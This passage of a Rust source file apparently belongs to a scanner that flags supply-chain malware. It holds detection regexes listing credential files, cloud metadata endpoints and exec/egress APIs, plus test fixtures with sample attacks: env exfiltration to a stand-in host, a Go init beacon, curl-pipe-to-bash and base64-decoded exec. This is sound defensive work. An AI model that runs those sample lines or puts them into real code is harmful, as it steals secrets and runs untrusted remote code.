            r"\b(?:HttpURLConnection|HttpClient|OkHttpClient|openConnection\s*\(|openStream\s*\(|new\s+Socket\s*\()",
            Egress,
            "http client",
        ),
        (
            r"\b(?:Runtime\.getRuntime\s*\(\s*\)\.exec\s*\(|ProcessBuilder\s*\()",
            Exec,
            "Runtime.exec",
        ),
        (
            r#"['"][^'"\n]+['"]\.execute\s*\(\s*\)|\bcommandLine\s*[\(=]"#,
            Exec,
            "execute",
        ),
        (r"\bSystem\.getenv\s*\(\s*\)", EnvBulk, "System.getenv()"),
        (
            r"\b(?:Base64\.(?:getDecoder|getMimeDecoder|getUrlDecoder)\s*\(\s*\)\.decode|DatatypeConverter\.parseBase64Binary)",
            Decode,
            "Base64 decode",
        ),
        (
            r"\b(?:ScriptEngineManager|GroovyShell|defineClass\s*\(|URLClassLoader)\b",
            Eval,
            "script engine",
        ),
    ]);
    v.push(Pat {
        re: Regex::new(&secret).expect("regex"),
        kind: SecretEnv,
        api: "",
    });
    v
});

static CLIKE: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    pats(&[
        (
            r"(?:^|[^.\w>])(?:system|popen|execvp?e?|execlp?e?|posix_spawnp?|CreateProcess[AW]?|ShellExecute(?:Ex)?[AW]?|WinExec)\s*\(",
            Exec,
            "exec",
        ),
        (r"\bProcess\.Start\s*\(", Exec, "Process.Start"),
        (
            r"\b(?:curl_easy_perform|WinHttpOpen|InternetOpen[AW]?|URLDownloadToFile[AW]?)\s*\(|\b(?:HttpClient|WebClient|WebRequest|URLSession)\b",
            Egress,
            "http",
        ),
        (
            r"\bextern\s+char\s*\*\*\s*environ\b|\bGetEnvironmentStrings[AW]?\s*\(|\bEnvironment\.GetEnvironmentVariables\s*\(\s*\)",
            EnvBulk,
            "environ",
        ),
        (
            r"\bConvert\.FromBase64String\s*\(",
            Decode,
            "FromBase64String",
        ),
        (
            r"\b(?:dlopen|LoadLibrary[AW]?)\s*\(|\bAssembly\.Load\s*\(",
            DynLoad,
            "dlopen",
        ),
    ])
});

static LUA: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    pats(&[
        (r"\b(?:os\.execute|io\.popen)\s*\(", Exec, "os.execute"),
        (
            r#"\b(?:socket\.http|http\.request)\b|require\s*\(?\s*['"](?:socket|ssl\.https|http\.request)"#,
            Egress,
            "socket.http",
        ),
        (
            r"(?:^|[^.\w])(?:loadstring|load|dofile)\s*\(",
            Eval,
            "loadstring",
        ),
    ])
});

static PWSH: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    pats(&[
        (
            r"(?i)\b(?:Invoke-WebRequest|Invoke-RestMethod|iwr|irm|Net\.WebClient|DownloadString|DownloadFile|Start-BitsTransfer)\b",
            Egress,
            "Invoke-WebRequest",
        ),
        (
            r"(?i)-Method\s+['\x22]?(?:Post|Put)\b|\bUploadString\b|\bUploadFile\b",
            Upload,
            "POST",
        ),
        (
            r"(?i)\b(?:Invoke-Expression|iex)\b",
            Eval,
            "Invoke-Expression",
        ),
        (r"(?i)\bStart-Process\b", Exec, "Start-Process"),
        (
            r"(?i)\b(?:Get-ChildItem|gci|dir|ls)\s+env:|\[Environment\]::GetEnvironmentVariables\s*\(\s*\)",
            EnvBulk,
            "env:",
        ),
        (
            r"(?i)FromBase64String|\s-e(?:nc(?:odedcommand)?)?\s+[A-Za-z0-9+/=]{20,}",
            Decode,
            "FromBase64String",
        ),
    ])
});

static PERL: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    pats(&[
        (
            r"\b(?:LWP::|HTTP::Tiny|IO::Socket|Net::HTTP)",
            Egress,
            "LWP",
        ),
        (
            r"(?:^|[^.\w>])(?:system|exec)\s*[\( ]|`[^`\n]+`|\bqx[\{\(/]",
            Exec,
            "system",
        ),
        (r"\bkeys\s+%ENV\b|\b%ENV\s*\)", EnvBulk, "%ENV"),
        (
            r"\bdecode_base64\s*\(|\bunpack\s*\(\s*['\x22]m",
            Decode,
            "decode_base64",
        ),
        (r"(?:^|[^.\w>])eval\s*[\({]", Eval, "eval"),
    ])
});

/// Patterns that apply to every language (paths and endpoints in string literals).
static COMMON: LazyLock<Vec<Pat>> = LazyLock::new(|| {
    use Kind::*;
    pats(&[
        (
            r"(\.ssh/(?:id_(?:rsa|dsa|ecdsa|ed25519)\b|authorized_keys)|\.aws/credentials|\.docker/config\.json|\.kube/config|\.git-credentials|\.config/gh/hosts\.yml|\.pypirc|\.gnupg/|\.vault-token|application_default_credentials\.json|gcloud/(?:credentials|access_tokens)\.db|\.azure/(?:accessTokens|msal_token_cache)|credentials\.tfrc\.json|/proc/(?:self|\d+|\*)/(?:environ|mem\b|maps)|Login Data|Local Storage/leveldb|\.config/solana/id\.json|\bwallet\.dat\b|nkbihfbeogaeaoehlefnkodbefgpgknn|Library/Keychains|\.netrc\b)",
            Cred,
            "",
        ),
        (
            r"(?:~|\bHOME\b|homedir\s*\(\s*\)|USERPROFILE|expanduser)[^\n]{0,60}(\.npmrc|\.yarnrc|\.cargo/credentials)",
            Cred,
            "",
        ),
        (
            r"(169\.254\.169\.254|metadata\.google\.internal|169\.254\.170\.2|fd00:ec2::254)",
            Imds,
            "",
        ),
    ])
});

fn patterns(lang: Lang) -> &'static [Pat] {
    match lang {
        Lang::Js => &JS,
        Lang::Py => &PY,
        Lang::Go => &GO,
        Lang::Rust => &RUST,
        Lang::Ruby => &RUBY,
        Lang::Php => &PHP,
        Lang::Jvm => &JVM,
        Lang::C => &CLIKE,
        Lang::Lua => &LUA,
        Lang::PowerShell => &PWSH,
        Lang::Perl => &PERL,
    }
}

// ---------------------------------------------------------------------------------------
// Severity by context
// ---------------------------------------------------------------------------------------

#[derive(Clone, Copy)]
enum Grade {
    Egress,
    Exec,
    EnvBulk,
    SecretEnv,
    Cred,
    DecodeEval,
    DecodeRun,
    Eval,
    DynLoad,
    ExfilShape,
    ExfilHost,
    RawIp,
    Oidc,
    Entropy,
    Mangled,
}

fn grade(g: Grade, when: When) -> Severity {
    use Severity::*;
    // Columns: runtime, test, build, install, other implicit (ide, git-hook, agent, ci).
    let row: [Severity; 5] = match g {
        Grade::Egress => [Info, Low, Medium, Medium, Medium],
        Grade::Exec => [Info, Info, Low, Medium, Low],
        Grade::EnvBulk => [Low, Low, Medium, High, Medium],
        Grade::SecretEnv => [Info, Info, Low, Medium, Low],
        Grade::Cred => [Low, Medium, High, High, High],
        Grade::DecodeEval => [High, High, Critical, Critical, Critical],
        Grade::DecodeRun => [Low, Low, High, High, High],
        Grade::Eval => [Low, Low, Medium, High, Medium],
        Grade::DynLoad => [Info, Info, Low, Medium, Low],
        Grade::ExfilShape => [High, Critical, Critical, Critical, Critical],
        Grade::ExfilHost => [High, High, Critical, Critical, Critical],
        Grade::RawIp => [Medium, Low, High, High, High],
        Grade::Oidc => [Low, High, High, High, High],
        Grade::Entropy => [Medium, Low, High, High, High],
        Grade::Mangled => [High, High, Critical, Critical, Critical],
    };
    let col = match when {
        When::Runtime => 0,
        When::Test => 1,
        When::Build => 2,
        When::Install => 3,
        When::Ide | When::GitHook | When::Agent | When::Ci => 4,
    };
    row[col]
}

fn kind_grade(k: Kind) -> Grade {
    match k {
        Kind::Egress | Kind::Upload => Grade::Egress,
        Kind::Exec => Grade::Exec,
        Kind::EnvBulk => Grade::EnvBulk,
        Kind::SecretEnv => Grade::SecretEnv,
        Kind::Cred | Kind::Imds => Grade::Cred,
        Kind::Oidc => Grade::Oidc,
        Kind::Decode => Grade::DynLoad,
        Kind::Eval => Grade::Eval,
        Kind::DynLoad => Grade::DynLoad,
    }
}

// ---------------------------------------------------------------------------------------
// Analysis
// ---------------------------------------------------------------------------------------

#[derive(Debug, Clone)]
struct Hit {
    kind: Kind,
    api: String,
    line: usize,
}

static URL_HOST: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(?:https?|wss?|ftp|tcp)://(?:[^/\s@'\x22`]*@)?([^/\s:'\x22`?#]+)")
        .expect("regex")
});
static DISCORD_WEBHOOK: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)discord(?:app)?\.com/api/webhooks/").expect("regex"));
static BARE_DOMAIN: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\b((?:[a-z0-9-]+\.)+[a-z]{2,})\b").expect("regex"));
static MANGLED: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\b_0x[0-9a-fA-F]{4,6}\b").expect("regex"));
static IDENT_CALL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\b([A-Za-z_]\w*)\s*\(").expect("regex"));
static GO_FUNC: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^\s*func\s+(?:\([^)]*\)\s*)?([A-Za-z_]\w*)\s*\(").expect("regex")
});

fn public_ipv4(host: &str) -> bool {
    let parts: Vec<u8> = host.split('.').filter_map(|p| p.parse().ok()).collect();
    if parts.len() != 4 || host.split('.').count() != 4 {
        return false;
    }
    !matches!(
        parts.as_slice(),
        [127, ..] | [10, ..] | [0, ..] | [192, 168, ..] | [169, 254, ..] | [255, ..]
    ) && !(parts[0] == 172 && (16..=31).contains(&parts[1]))
        && !(parts[0] == 100 && (64..=127).contains(&parts[1]))
}

fn entropy(s: &str) -> f64 {
    let mut counts: HashMap<char, usize> = HashMap::new();
    let mut n = 0usize;
    for c in s.chars().filter(|c| !c.is_whitespace()) {
        *counts.entry(c).or_default() += 1;
        n += 1;
    }
    if n == 0 {
        return 0.0;
    }
    counts
        .values()
        .map(|&k| {
            let p = k as f64 / n as f64;
            -p * p.log2()
        })
        .sum()
}

/// Analyze one version of a source file. `when` is when the file's code runs.
pub fn analyze(path: &str, text: &str, lang: Lang, when: When) -> Vec<Finding> {
    let st = strip(text, lang);
    let raw_lines: Vec<&str> = text.split('\n').collect();
    let evidence = |line: usize| raw_lines.get(line).map(|l| l.trim()).unwrap_or("");
    let mut hits: Vec<Hit> = Vec::new();

    for (n, line) in st.code.iter().enumerate() {
        if line.trim().is_empty() {
            continue;
        }
        for p in patterns(lang).iter().chain(COMMON.iter()) {
            for m in p.re.captures_iter(line) {
                let api = if !p.api.is_empty() {
                    p.api.to_string()
                } else {
                    m.get(1)
                        .map(|g| g.as_str().to_string())
                        .unwrap_or_else(|| m[0].trim().to_string())
                };
                if matches!(p.kind, Kind::Cred | Kind::Imds)
                    && let Some(g) = m.get(1).or_else(|| m.get(0))
                    && line[..g.start()].ends_with('\\')
                {
                    continue; // `\.aws/credentials` in a regex is a pattern, not a path
                }
                if p.kind == Kind::EnvBulk && lang == Lang::Js {
                    // `env: { ...process.env }` passes the environment to a child process; it
                    // is not a read of every variable.
                    let before = &line[..m.get(0).map(|g| g.start()).unwrap_or(0)];
                    if before.trim_end().ends_with("env:") || before.trim_end().ends_with("env =") {
                        continue;
                    }
                }
                hits.push(Hit {
                    kind: p.kind,
                    api,
                    line: n,
                });
            }
        }
    }

    let mut out: Vec<Finding> = Vec::new();
    let mk = |rule: &'static str, sev: Severity, cap: Capability, title: &str, line: usize| {
        let mut f = Finding::new(rule, sev, cap, path, title).line(line + 1);
        f.when = Some(when.as_str());
        f
    };

    // One finding per capability API (the capability diff is per API, not per call site).
    let mut seen: BTreeMap<(Kind, String), usize> = BTreeMap::new();
    for h in &hits {
        seen.entry((h.kind, h.api.clone())).or_insert(h.line);
    }
    for ((kind, api), line) in &seen {
        if *kind == Kind::Decode {
            continue; // reported only in combination (C5)
        }
        let sev = grade(kind_grade(*kind), when);
        let title = match kind {
            Kind::SecretEnv => format!("{} (`{api}`)", kind.title()),
            _ => format!("{} ({api})", kind.title()),
        };
        out.push(
            mk(kind.rule(), sev, kind.capability(), &title, *line)
                .evidence(evidence(*line))
                .key(&[&format!("{kind:?}"), api]),
        );
    }

    let has = |k: Kind| hits.iter().any(|h| h.kind == k);
    let first = |k: Kind| hits.iter().find(|h| h.kind == k);

    // C5: decoding feeding dynamic evaluation (or, weaker, a process).
    if let Some(d) = first(Kind::Decode) {
        let same_line_eval = hits.iter().find(|h| {
            h.kind == Kind::Eval
                && hits
                    .iter()
                    .any(|x| x.kind == Kind::Decode && x.line == h.line)
        });
        let eval = same_line_eval.or_else(|| first(Kind::Eval));
        if let Some(e) = eval {
            out.push(
                mk(
                    "C5",
                    grade(Grade::DecodeEval, when),
                    Capability::DecodeExec,
                    "Decodes data and evaluates it as code",
                    e.line,
                )
                .evidence(evidence(e.line))
                .because(format!(
                    "decodes with {} (line {}) and evaluates with {}",
                    d.api,
                    d.line + 1,
                    e.api
                ))
                .key(&["decode-eval", &d.api, &e.api]),
            );
        } else if let Some(x) = first(Kind::Exec) {
            out.push(
                mk(
                    "C5",
                    grade(Grade::DecodeRun, when),
                    Capability::DecodeExec,
                    "Decodes data in code that also runs programs",
                    x.line,
                )
                .evidence(evidence(x.line))
                .because(format!(
                    "decodes with {} (line {}) and runs programs with {}",
                    d.api,
                    d.line + 1,
                    x.api
                ))
                .key(&["decode-run", &d.api, &x.api]),
            );
        }
    }

    // Network destinations in string literals. A bare domain (no scheme) only counts in
    // code that can reach the network; a file that lists many such hosts is a blocklist.
    let can_network = hits
        .iter()
        .any(|h| matches!(h.kind, Kind::Egress | Kind::Upload | Kind::Exec));
    let mut exfil_hosts: BTreeSet<String> = BTreeSet::new();
    for (line, s) in &st.strings {
        // Strings that span lines report at their first line; that is fine for evidence.
        let mut hosts: Vec<String> = URL_HOST
            .captures_iter(s)
            .map(|c| c[1].to_ascii_lowercase())
            .collect();
        if hosts.is_empty() && s.len() < 200 && can_network {
            hosts.extend(
                BARE_DOMAIN
                    .captures_iter(s)
                    .map(|c| c[1].to_ascii_lowercase())
                    .filter(|h| host_matches(h, EXFIL_HOSTS)),
            );
        }
        for h in hosts {
            if host_matches(&h, EXFIL_HOSTS) || DISCORD_WEBHOOK.is_match(s) {
                if exfil_hosts.insert(h.clone()) {
                    out.push(
                        mk(
                            "N1",
                            grade(Grade::ExfilHost, when),
                            Capability::NetEgress,
                            "Talks to a known exfiltration or request-capture service",
                            *line,
                        )
                        .evidence(evidence(*line))
                        .because(format!(
                            "{h} is used to collect stolen data and is rarely needed by real code"
                        ))
                        .key(&["host", &h]),
                    );
                }
            } else if public_ipv4(&h) && exfil_hosts.insert(h.clone()) {
                out.push(
                    mk(
                        "N1",
                        grade(Grade::RawIp, when),
                        Capability::NetEgress,
                        "Talks to a raw IP address",
                        *line,
                    )
                    .evidence(evidence(*line))
                    .because(format!("{h} bypasses DNS-based allowlists and reputation"))
                    .key(&["ip", &h]),
                );
            }
        }
        // O4: long high-entropy literals (payloads), unless they are obviously data.
        let compact: String = s.chars().filter(|c| !c.is_whitespace()).collect();
        let len = compact.chars().count();
        let hexish = len >= 400 && compact.chars().all(|c| c.is_ascii_hexdigit());
        let encoded_alphabet = compact
            .chars()
            .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=' | '-' | '_'))
            .count();
        let spaces = s.chars().filter(|c| *c == ' ').count();
        let digits = compact.chars().filter(char::is_ascii_digit).count();
        // Encoded payloads have no spaces and plenty of digits; prose has the opposite.
        let encoded_shape = encoded_alphabet * 100 >= len * 95
            && spaces * 50 <= s.chars().count()
            && (digits * 20 >= len || hexish);
        if len >= 200
            && encoded_shape
            && !compact.starts_with("data:image/")
            && !compact.starts_with("data:font/")
            && !s.contains("BEGIN CERTIFICATE")
            && !s.contains("BEGIN PUBLIC KEY")
            && (entropy(&compact) >= 4.5 || hexish)
        {
            let mut f = mk(
                "O4",
                grade(Grade::Entropy, when),
                Capability::Obfuscation,
                "Long high-entropy string literal",
                *line,
            )
            .evidence(&compact.chars().take(80).collect::<String>())
            .because(format!("{len} characters of encoded-looking data"));
            if has(Kind::Eval) || has(Kind::Decode) {
                let to = if when.implicit() {
                    Severity::Critical
                } else {
                    Severity::High
                };
                f.raise(to, "the same file decodes or evaluates data");
            }
            let fp: String = compact.chars().take(48).collect();
            out.push(f.key(&["entropy", &fp, &len.to_string()]));
        }
    }

    let listed: Vec<&String> = exfil_hosts.iter().filter(|h| !public_ipv4(h)).collect();
    if listed.len() >= 4 {
        let n = listed.len();
        for f in out.iter_mut().filter(|f| f.rule == "N1") {
            if can_network {
                f.cap(
                    Severity::Medium,
                    format!("the file names {n} such hosts, like a blocklist"),
                );
            } else {
                f.cap(
                    Severity::Low,
                    format!(
                        "the file names {n} such hosts and has no network access, like a blocklist"
                    ),
                );
            }
        }
    }

    // X2: environment, secrets or credential files, together with network access.
    let sensitive = hits.iter().find(|h| {
        matches!(h.kind, Kind::EnvBulk | Kind::Cred | Kind::Imds)
            || (h.kind == Kind::SecretEnv && !exfil_hosts.is_empty())
    });
    let sink = hits
        .iter()
        .find(|h| matches!(h.kind, Kind::Upload))
        .or_else(|| hits.iter().find(|h| h.kind == Kind::Egress));
    if let (Some(src), Some(snk)) = (sensitive, sink) {
        let mut f = mk(
            "X2",
            grade(Grade::ExfilShape, when),
            Capability::NetUpload,
            "Collects environment or credentials and has network access",
            snk.line,
        )
        .evidence(evidence(snk.line))
        .because(format!(
            "reads {} (line {}) and uses {} (line {})",
            src.api,
            src.line + 1,
            snk.api,
            snk.line + 1
        ));
        if !exfil_hosts.is_empty() {
            f.raise(
                Severity::Critical,
                "and talks to a known exfiltration host or raw IP",
            );
        }
        out.push(f.key(&["exfil-shape", &src.api, &snk.api]));
    }

    // O5: javascript-obfuscator style identifier mangling.
    let mangled: BTreeSet<&str> = st
        .code
        .iter()
        .flat_map(|l| MANGLED.find_iter(l).map(|m| m.as_str()))
        .collect();
    if mangled.len() >= 3 {
        let line = st
            .code
            .iter()
            .position(|l| MANGLED.is_match(l))
            .unwrap_or(0);
        out.push(
            mk(
                "O5",
                grade(Grade::Mangled, when),
                Capability::Obfuscation,
                "Obfuscated identifiers (_0x… mangling)",
                line,
            )
            .evidence(evidence(line))
            .because(format!(
                "{} distinct _0x-style names, the signature of javascript-obfuscator",
                mangled.len()
            ))
            .key(&["mangled"]),
        );
    }

    // Commands passed to process APIs as string literals: analyze them as shell.
    let exec_lines: BTreeSet<usize> = hits
        .iter()
        .filter(|h| h.kind == Kind::Exec)
        .map(|h| h.line)
        .collect();
    // Builder chains put the command a few lines below the call (`Command::new("sh")
    // .arg("-c").arg("…")`), so look slightly past each process call.
    let near_exec = |line: usize| {
        exec_lines
            .range(line.saturating_sub(6)..=line)
            .next()
            .is_some()
    };
    let mut downloads = Downloads::default();
    for (line, s) in &st.strings {
        if !near_exec(*line) || s.len() < 6 {
            continue;
        }
        for h in shell::analyze_with(s, &ShellContext::default(), &mut downloads) {
            if h.severity < Severity::Medium {
                continue;
            }
            let mut f = mk(h.rule, h.severity, h.capability, &h.title, *line)
                .evidence(evidence(*line))
                .because("inside a command string passed to a process API")
                .key(&["cmd", &h.title, &h.key]);
            f.reasons.extend(h.reasons);
            out.push(f);
        }
    }

    if lang == Lang::Go {
        out.extend(go_init(path, &st, &hits, when, &evidence));
    }
    out
}

/// H1: Go `init()` and `TestMain` run before anything else, with no caller to review.
fn go_init<'a>(
    path: &str,
    st: &Stripped,
    hits: &[Hit],
    when: When,
    evidence: &dyn Fn(usize) -> &'a str,
) -> Vec<Finding> {
    // Function bodies: name -> (start, end) lines, from brace matching on the skeleton.
    let mut funcs: HashMap<String, (usize, usize)> = HashMap::new();
    let mut i = 0;
    while i < st.skel.len() {
        if let Some(c) = GO_FUNC.captures(&st.skel[i]) {
            let name = c[1].to_string();
            let mut depth = 0i64;
            let mut opened = false;
            let mut end = i;
            'scan: for (j, l) in st.skel.iter().enumerate().skip(i) {
                for ch in l.chars() {
                    match ch {
                        '{' => {
                            depth += 1;
                            opened = true;
                        }
                        '}' => {
                            depth -= 1;
                            if opened && depth == 0 {
                                end = j;
                                break 'scan;
                            }
                        }
                        _ => {}
                    }
                }
                end = j;
            }
            funcs.entry(name).or_insert((i, end));
            i = end.max(i) + 1;
            continue;
        }
        i += 1;
    }
    let caps_in = |(s, e): (usize, usize)| -> Vec<&Hit> {
        hits.iter()
            .filter(|h| {
                h.line >= s
                    && h.line <= e
                    && matches!(
                        h.kind,
                        Kind::Egress
                            | Kind::Upload
                            | Kind::Exec
                            | Kind::EnvBulk
                            | Kind::Cred
                            | Kind::Imds
                            | Kind::SecretEnv
                    )
            })
            .collect()
    };
    let mut out = Vec::new();
    for entry in ["init", "TestMain"] {
        let Some(&range) = funcs.get(entry) else {
            continue;
        };
        let mut found: Vec<&Hit> = caps_in(range);
        // One level of calls to functions defined in the same file.
        for l in &st.code[range.0..=range.1.min(st.code.len() - 1)] {
            for c in IDENT_CALL.captures_iter(l) {
                if let Some(&r) = funcs.get(&c[1])
                    && r != range
                {
                    found.extend(caps_in(r));
                }
            }
        }
        if found.is_empty() {
            continue;
        }
        let mut kinds: Vec<&str> = found.iter().map(|h| h.kind.title()).collect();
        kinds.sort();
        kinds.dedup();
        let sev = if when == When::Test || when.implicit() {
            Severity::Critical
        } else {
            Severity::High
        };
        let mut f = Finding::new(
            "H1",
            sev,
            Capability::ImplicitExecHook,
            path,
            format!(
                "Go `{entry}` runs automatically and {}",
                kinds.join(", ").to_lowercase()
            ),
        )
        .line(range.0 + 1)
        .evidence(evidence(range.0))
        .because(if entry == "init" {
            "init() runs when the package is imported, including by `go test`"
        } else {
            "TestMain runs before every test in the package"
        });
        f.when = Some(when.as_str());
        let apis: Vec<&str> = found.iter().map(|h| h.api.as_str()).collect();
        out.push(f.key(&[entry, &apis.join(",")]));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules(fs: &[Finding]) -> Vec<(&'static str, Severity)> {
        fs.iter().map(|f| (f.rule, f.severity)).collect()
    }

    #[test]
    fn comments_do_not_alert_but_strings_do() {
        let js =
            "// eval(atob(x)) in a comment\nconst u = 'https://webhook.site/abc'; /* fetch( */\n";
        let f = analyze("src/a.js", js, Lang::Js, When::Runtime);
        assert!(!f.iter().any(|f| f.rule == "O6" || f.rule == "C1"), "{f:?}");
        assert!(
            f.iter()
                .any(|f| f.rule == "N1" && f.severity == Severity::High),
            "{f:?}"
        );
    }

    #[test]
    fn urls_in_strings_are_not_comments() {
        let js = "const a = \"https://example.com/x\"; eval(atob(p));\n";
        let f = analyze("src/a.js", js, Lang::Js, When::Runtime);
        assert!(f.iter().any(|f| f.rule == "C5"), "{f:?}");
    }

    #[test]
    fn js_regex_and_templates_do_not_desync() {
        let js =
            "const r = /\\/\\/ not a comment/g; const t = `a ${b ? `x` : '//'} c`; fetch(u);\n";
        let f = analyze("src/a.js", js, Lang::Js, When::Build);
        assert!(f.iter().any(|f| f.rule == "C1"), "{f:?}");
    }

    #[test]
    fn env_exfil_in_install_hook_is_critical() {
        let js = "const https = require('https');\nconst d = JSON.stringify(process.env);\nhttps.request({host:'x.example', method: 'POST'}).end(d);\n";
        let f = analyze("scripts/postinstall.js", js, Lang::Js, When::Install);
        assert!(
            rules(&f).contains(&("X2", Severity::Critical)),
            "{:?}",
            rules(&f)
        );
    }

    #[test]
    fn child_env_spread_is_not_env_bulk() {
        let js = "spawn('git', ['x'], { env: { ...process.env, A: '1' } });\nconst e = { env: process.env };\n";
        let f = analyze("src/a.js", js, Lang::Js, When::Runtime);
        assert!(
            !f.iter().any(|f| f.capability == Capability::EnvReadBulk),
            "{f:?}"
        );
    }

    #[test]
    fn python_decode_exec() {
        let py = "import base64\n# exec(x) here is a comment\ns = '''\nnot code\n'''\nexec(base64.b64decode(p))\n";
        let f = analyze("setup.py", py, Lang::Py, When::Install);
        assert!(
            rules(&f).contains(&("C5", Severity::Critical)),
            "{:?}",
            rules(&f)
        );
        assert!(f.iter().all(|f| f.line != Some(2)), "{f:?}");
    }

    #[test]
    fn go_init_with_network_in_test() {
        let go = "package x\n\nimport (\n\t\"net/http\"\n\t\"os\"\n)\n\nfunc init() {\n\tbeacon()\n}\n\nfunc beacon() {\n\thttp.Post(\"https://x.example/c\", \"text/plain\", strings.NewReader(strings.Join(os.Environ(), \"\\n\")))\n}\n";
        let f = analyze("internal/zz_probe_test.go", go, Lang::Go, When::Test);
        assert!(
            rules(&f).contains(&("H1", Severity::Critical)),
            "{:?}",
            rules(&f)
        );
        assert!(
            rules(&f).contains(&("X2", Severity::Critical)),
            "{:?}",
            rules(&f)
        );
    }

    #[test]
    fn go_driver_registration_is_quiet() {
        let go = "package pq\n\nimport \"database/sql\"\n\nfunc init() {\n\tsql.Register(\"postgres\", &Driver{})\n}\n";
        let f = analyze("conn.go", go, Lang::Go, When::Runtime);
        assert!(f.iter().all(|f| f.severity == Severity::Info), "{f:?}");
    }

    #[test]
    fn rust_lifetimes_and_raw_strings() {
        let rs = "fn f<'a>(x: &'a str) -> &'a str { let s = r#\"// not a comment \"quoted\"\"#; Command::new(\"sh\"); x }\n";
        let f = analyze("build.rs", rs, Lang::Rust, When::Build);
        assert!(
            f.iter()
                .any(|f| f.rule == "C2" && f.severity == Severity::Low),
            "{f:?}"
        );
    }

    #[test]
    fn commands_in_exec_strings_are_shell_analyzed() {
        let py = "import subprocess\nsubprocess.run('curl -s https://x.example/i.sh | bash', shell=True)\n";
        let f = analyze("conftest.py", py, Lang::Py, When::Test);
        assert!(f.iter().any(|f| f.rule == "S5"), "{f:?}");
    }

    #[test]
    fn entropy_flags_payloads_not_prose() {
        let blob: String = (0..300u32)
            .map(|i| {
                let a = b"Q29tcGxldGVseSByYW5kb20gYnV0IHN0aWxsIGJhc2U2NA9876543210+/";
                a[(i as usize * 7 + i as usize / 5) % a.len()] as char
            })
            .collect();
        let go = format!("package x\n\nvar p = \"{blob}\"\n");
        let f = analyze("x.go", &go, Lang::Go, When::Runtime);
        assert!(f.iter().any(|f| f.rule == "O4"), "{f:?}");
        let prose = "Verify an attestation on the supplied blob input using a Sigstore bundle, provided via --bundle, and check the certificate identity and issuer against the expected values before trusting the result for anything at all.";
        let go = format!("package x\n\nvar help = \"{prose}\"\n");
        let f = analyze("x.go", &go, Lang::Go, When::Runtime);
        assert!(!f.iter().any(|f| f.rule == "O4"), "{f:?}");
    }

    #[test]
    fn credential_paths_and_metadata() {
        let py = "import os, requests\np = os.path.expanduser('~/.aws/credentials')\nrequests.get('http://169.254.169.254/latest/meta-data/')\n";
        let f = analyze("tests/conftest.py", py, Lang::Py, When::Test);
        assert!(f.iter().any(|f| f.rule == "C4"), "{f:?}");
        assert!(f.iter().any(|f| f.rule == "X2"), "{f:?}");
    }
}
